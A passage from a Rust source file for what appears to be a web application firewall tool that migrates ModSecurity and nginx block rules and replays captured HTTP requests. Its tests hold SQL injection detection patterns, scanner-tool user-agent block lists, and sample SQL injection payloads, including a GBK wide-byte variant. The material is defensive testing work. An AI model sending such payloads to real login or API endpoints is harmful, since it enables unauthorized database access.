            let summary = diff_replay_frames(&decoded, &base, &cand, sem_engine.as_ref());
            println!(
                "{}",
                serde_json::to_string_pretty(&summary).map_err(|e| e.to_string())?
            );
        }
    }
    Ok(())
}

fn main() -> ExitCode {
    let cli = Cli::parse();
    match run(cli) {
        Ok(()) => ExitCode::SUCCESS,
        Err(err) => {
            eprintln!("error: {err}");
            ExitCode::FAILURE
        }
    }
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn migrates_seclang_linear_rules_and_flags_backtracking_for_manual_review() {
        let seclang = r#"
# Linear SQLi rule with line continuation
SecRule ARGS "@rx (?i)union\s+select" \
  "id:942100,phase:2,deny,msg:'SQLi'"
SecRule REQUEST_HEADERS:User-Agent "@contains sqlmap" "id:913100,deny"
# Unsupported backtracking lookahead must trigger manual review
SecRule ARGS "@rx (?=admin)" "id:999001,deny"
"#;
        let (specs, report) = migrate_seclang(seclang, RuleMode::Shadow, "secops");
        assert_eq!(report.migrated_count, 2);
        assert_eq!(report.needs_manual_review_count, 1);
        assert_eq!(report.manual_review[0].id, "modsec-999001");
        CompiledPolicySet::compile(&specs, true).unwrap();
    }

    #[test]
    fn migrates_nginx_map_and_compiles_all_crs_v4_subset_rules() {
        let nginx_map = r#"
map $http_user_agent $bad_bot {
    default 0;
    "~sqlmap" 1;
    "~nikto" 1;
}
"#;
        let specs = migrate_nginx_map(nginx_map, MapField::Ua, RuleMode::Shadow, "ops");
        assert_eq!(specs.len(), 1);
        CompiledPolicySet::compile(&specs, true).unwrap();

        let crs = build_crs_v4_subset(RuleMode::Shadow);
        assert_eq!(crs.len(), 6);
        CompiledPolicySet::compile(&crs, true).unwrap();
    }

    #[test]
    fn side_by_side_diff_quantifies_baseline_vs_candidate_semantic_coverage() {
        let make_frame = |raw_http: &[u8]| WireFrame {
            meta: FrameMeta {
                timestamp_ms: 1_700_000_000_000,
                client_ip: "198.51.100.10".to_string(),
                ja4: None,
                backend_profile: "nginx-go".to_string(),
            },
            raw_http: raw_http.to_vec(),
        };
        let frames = vec![
            make_frame(b"GET /items?q=hello HTTP/1.1\r\nHost: api.example.com\r\n\r\n"),
            make_frame(b"GET /items?id=1'%20OR%201=1-- HTTP/1.1\r\nHost: api.example.com\r\n\r\n"),
        ];

        let baseline = CompiledPolicySet::empty();
        let candidate = CompiledPolicySet::empty();
        let sem = SemanticEngine::from_config(&SemanticConfigSection {
            enabled: true,
            mode: SemanticModeConfig::Enforce,
            paranoia_level: 1,
            anomaly_threshold: 8,
            ..SemanticConfigSection::default()
        });

        let summary = diff_replay_frames(&frames, &baseline, &candidate, Some(&sem));
        assert_eq!(summary.total_frames, 2);
        assert_eq!(summary.baseline_blocked, 0);
        assert_eq!(summary.candidate_blocked, 1);
        assert_eq!(summary.candidate_only, 1);
        assert_eq!(summary.neither_blocked, 1);
    }

    #[test]
    fn seclang_action_msg_bypass_stays_block_nginx_ci_tilde_and_gbk_diff_preserved() {
        let seclang = r#"
SecRuleEngine On
SecRule REQUEST_HEADERS:User-Agent "@contains nikto" "id:913101,phase:1,deny,msg:'SQLi bypass attempt'"
SecRule ARGS "@contains admin" "id:913102,phase:2,pass,msg:'Password probe'"
"#;
        let (specs, report) = migrate_seclang(seclang, RuleMode::Enforce, "secops");
        assert_eq!(report.skipped_count, 0);
        assert_eq!(specs.len(), 2);
        assert_eq!(specs[0].action, "block");
        assert_eq!(specs[0].mode, RuleMode::Enforce);
        assert_eq!(specs[1].action, "block");
        assert_eq!(specs[1].mode, RuleMode::Shadow);
        CompiledPolicySet::compile(&specs, true).unwrap();

        let nginx_ci = "map $http_user_agent $bad_bot {\n    \"~*Nikto\" 1;\n}\n";
        let map_specs = migrate_nginx_map(nginx_ci, MapField::Ua, RuleMode::Enforce, "ops");
        assert!(map_specs[0].expr.contains("(?i)Nikto"));
        CompiledPolicySet::compile(&map_specs, true).unwrap();

        // Raw non-UTF-8 GBK wide-byte body preserved during diff_replay_frames.
        let gbk_frame = WireFrame {
            meta: FrameMeta {
                timestamp_ms: 1_700_000_000_001,
                client_ip: "198.51.100.11".to_string(),
                ja4: None,
                backend_profile: "nginx-go".to_string(),
            },
            raw_http: b"POST /login HTTP/1.1\r\nHost: api.example.com\r\nContent-Type: text/plain\r\n\r\n1\xbf' OR 1=1--".to_vec(),
        };
        let sem = SemanticEngine::from_config(&SemanticConfigSection {
            enabled: true,
            mode: SemanticModeConfig::Enforce,
            paranoia_level: 1,
            anomaly_threshold: 8,
            ..SemanticConfigSection::default()
        });
        let diff = diff_replay_frames(
            &[gbk_frame],
            &CompiledPolicySet::empty(),
            &CompiledPolicySet::empty(),
            Some(&sem),
        );
        assert_eq!(diff.candidate_blocked, 1);
    }
}
